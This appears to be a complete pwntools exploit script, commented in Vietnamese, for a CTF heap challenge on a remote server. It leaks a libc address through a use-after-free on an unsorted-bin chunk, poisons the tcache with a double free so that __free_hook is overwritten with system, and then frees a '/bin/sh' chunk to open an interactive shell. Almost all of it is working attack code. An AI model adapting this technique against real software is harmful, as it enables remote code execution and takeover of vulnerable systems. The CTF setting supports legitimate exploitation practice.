from pwn import *
import sys

# --- Cấu hình Môi trường ---
context.arch = 'amd64'
context.endian = 'little'
# context.log_level = 'debug' # Bỏ comment để xem chi tiết kết nối và tương tác

# --- Thông tin Kết nối ---
HOST = 'ctf.nexus-security.club'
PORT = 2808

# --- Khai báo các địa chỉ quan trọng (Đã xác nhận từ kết quả leak) ---
LIBC_OFFSET_LEAK = 0x3ebc00   
FREE_HOOK_OFFSET = 0x3ed8e8   
SYSTEM_OFFSET = 0x4f440       

# Kích thước khối heap
CHUNK_SIZE = 0x500 # Unsorted Bin Leak
CHUNK_UAF = 0x80   # Tcache Poisoning (size 0x90)

# --- Khai báo Hàm tương tác ---

def choose(r, choice):
    r.sendlineafter(b"> ", str(choice).encode())

def add(r, index, size, content):
    choose(r, 1)
    r.sendlineafter(b"Index (0-9): ", str(index).encode())
    r.sendlineafter(b"Size: ", str(size).encode())
    r.sendlineafter(b"Content: ", content)

def delete(r, index):
    choose(r, 2)
    r.sendlineafter(b"Index: ", str(index).encode())

def show(r, index):
    choose(r, 3)
    r.sendlineafter(b"Index: ", str(index).encode())
    r.recvuntil(b"Data: ")
    
    leak_data = r.recv(8)
    r.recvline() 
    
    return leak_data

def edit(r, index, content):
    choose(r, 4)
    r.sendlineafter(b"Index: ", str(index).encode())
    r.sendlineafter(b"Content: ", content) 

# --- Hàm Khai thác Chính ---
def exploit():
    if len(sys.argv) > 1 and sys.argv[1] == 'remote':
        r = remote(HOST, PORT)
    else:
        log.error("Cần truyền đối số 'remote' để chạy trên server CTF.")
        return 
    
    log.info(f"Đã kết nối.")
    
    # --- Giai đoạn 1: Leak Libc Address (UAF trên Unsorted Bin) ---
    
    log.info("Bắt đầu Leak Libc Address...")
    # 1. Tạo khối lớn (Victim) và khối Guard
    add(r, 0, CHUNK_SIZE, b'A' * 8) 
    add(r, 1, CHUNK_SIZE, b'B' * 8) 
    
    # 2. Giải phóng khối Victim
    delete(r, 0) 
    
    # 3. Leak địa chỉ Libc
    leak_data = show(r, 0) 
    actual_libc_addr = u64(leak_data.ljust(8, b'\x00'))
    libc_base = actual_libc_addr - LIBC_OFFSET_LEAK  
    
    log.success(f"Địa chỉ Libc Leak: {hex(actual_libc_addr)}")
    log.success(f"Libc Base Address: {hex(libc_base)}")

    FREE_HOOK = libc_base + FREE_HOOK_OFFSET
    SYSTEM_ADDR = libc_base + SYSTEM_OFFSET
    log.info(f"__free_hook: {hex(FREE_HOOK)}")
    log.info(f"system: {hex(SYSTEM_ADDR)}")

    # 4. Giải phóng khối Guard để dọn dẹp Unsorted Bin (Ngăn chặn lỗi hợp nhất heap)
    delete(r, 1) 
    
    # --- Giai đoạn 2: Tcache Poisoning (Sử dụng FREE_HOOK - 8 và Padding) ---
    
    log.info("Bắt đầu Tcache Poisoning...")

    # 5. Tạo 2 khối kích thước CHUNK_UAF (0x80)
    add(r, 2, CHUNK_UAF, b'C' * 8) 
    add(r, 3, CHUNK_UAF, b'D' * 8) 
    
    # 6. Double Free Khối C
    delete(r, 2) 
    delete(r, 3) 
    delete(r, 2) # List: C -> D -> C (Poisoning)
    
    # 7. Cấp phát 1 (Index 4): Ghi đè fd của khối D thành FREE_HOOK - 8
    # FREE_HOOK - 8: Địa chỉ mà malloc sẽ tính toán để cấp phát tại FREE_HOOK
    add(r, 4, CHUNK_UAF, p64(FREE_HOOK - 8)) 
    
    # 8. Cấp phát 2 (Index 5): Lấy khối D. Tcache List: FREE_HOOK - 8
    add(r, 5, CHUNK_UAF, b'E' * 8) 
    
    # 9. Cấp phát 3 (Index 6): Lấy khối tại FREE_HOOK - 8.
    # Payload: p64(0) là 8 bytes Padding (ghi đè 8 byte cuối của chunk header giả) 
    #          p64(SYSTEM_ADDR) sẽ ghi đè chính xác FREE_HOOK
    log.info(f"Ghi địa chỉ system ({hex(SYSTEM_ADDR)}) vào FREE_HOOK.")
    add(r, 6, CHUNK_UAF, p64(0) + p64(SYSTEM_ADDR)) 
    
    # 10. Ghi /bin/sh vào khối an toàn
    add(r, 7, 0x10, b'/bin/sh\x00')
    
    # 11. free("/bin/sh") -> system("/bin/sh")
    delete(r, 7) 
    
    log.success("Đã gửi Payload cuối cùng. Kiểm tra Shell...")
    r.interactive()

# --- Thực thi Code ---
if __name__ == "__main__":
    exploit()